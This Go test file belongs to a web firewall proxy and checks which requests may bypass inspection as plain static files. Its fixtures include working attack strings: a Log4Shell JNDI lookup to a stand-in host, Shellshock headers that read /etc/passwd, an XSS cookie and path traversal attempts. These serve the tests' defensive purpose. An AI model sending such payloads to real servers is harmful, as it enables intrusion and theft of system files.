package proxy

import (
	"net/http"
	"net/http/httptest"
	"testing"

	"github.com/hostwall/hostwall/internal/config"
)

func TestStaticFastPath(t *testing.T) {
	mk := func(method, target string, hdr ...string) *http.Request {
		r := httptest.NewRequest(method, target, nil)
		r.Header.Set("User-Agent", "Mozilla/5.0 (X11; Linux x86_64) Chrome/131.0")
		r.Header.Set("Accept", "image/avif,image/webp,*/*")
		for i := 0; i+1 < len(hdr); i += 2 {
			r.Header.Set(hdr[i], hdr[i+1])
		}
		return r
	}
	fast := []*http.Request{
		mk("GET", "http://a.test/static/app.3f2a9c.js"),
		mk("GET", "http://a.test/wp-content/uploads/2026/11/hero-image_large.JPG"),
		mk("HEAD", "http://a.test/fonts/inter.woff2"),
		mk("GET", "http://a.test/favicon.ico", "Cookie", "session=abc123; theme=dark"),
	}
	for _, r := range fast {
		if !staticFastPath(r) {
			t.Errorf("%s %s should take the fast path", r.Method, r.URL)
		}
	}
	slow := map[string]*http.Request{
		"query string":        mk("GET", "http://a.test/app.js?v=1"),
		"empty query":         mk("GET", "http://a.test/app.js?"),
		"encoded path":        mk("GET", "http://a.test/%2e%2e/etc/passwd.png"),
		"traversal":           mk("GET", "http://a.test/static/../../etc/passwd.css"),
		"hidden segment":      mk("GET", "http://a.test/.git/logo.png"),
		"double slash":        mk("GET", "http://a.test//etc/x.png"),
		"semicolon":           mk("GET", "http://a.test/x.js;.php"),
		"php":                 mk("GET", "http://a.test/index.php"),
		"no extension":        mk("GET", "http://a.test/admin"),
		"json api":            mk("GET", "http://a.test/api/data.json"),
		"POST":                mk("POST", "http://a.test/app.js"),
		"log4shell UA":        mk("GET", "http://a.test/logo.png", "User-Agent", "${jndi:ldap://evil.example/a}"),
		"shellshock referer":  mk("GET", "http://a.test/logo.png", "Referer", "() { :; }; /bin/cat /etc/passwd"),
		"xss in cookie":       mk("GET", "http://a.test/logo.png", "Cookie", "x=<script>alert(1)</script>"),
		"traversal in header": mk("GET", "http://a.test/logo.png", "X-Original-Url", "/../../etc/passwd"),
		"space in path":       mk("GET", "http://a.test/my%20file.png"),
	}
	for name, r := range slow {
		if staticFastPath(r) {
			t.Errorf("%s: took the fast path", name)
		}
	}
}

func TestFastPathStillProxiesAndCounts(t *testing.T) {
	f := setup(t, config.Site{Domain: "app.test", Mode: config.ModeBlock})
	w := f.do("GET", "http://app.test/logo.png", "", nil)
	if w.Code != 200 {
		t.Fatalf("got %d", w.Code)
	}
	// A static-looking request with an attack in a header is inspected and blocked.
	w = f.do("GET", "http://app.test/logo.png", "", func(r *http.Request) {
		r.Header.Set("User-Agent", "() { :; }; /bin/bash -c 'cat /etc/passwd'")
	})
	if w.Code != http.StatusForbidden {
		t.Fatalf("shellshock on static path: got %d", w.Code)
	}
}
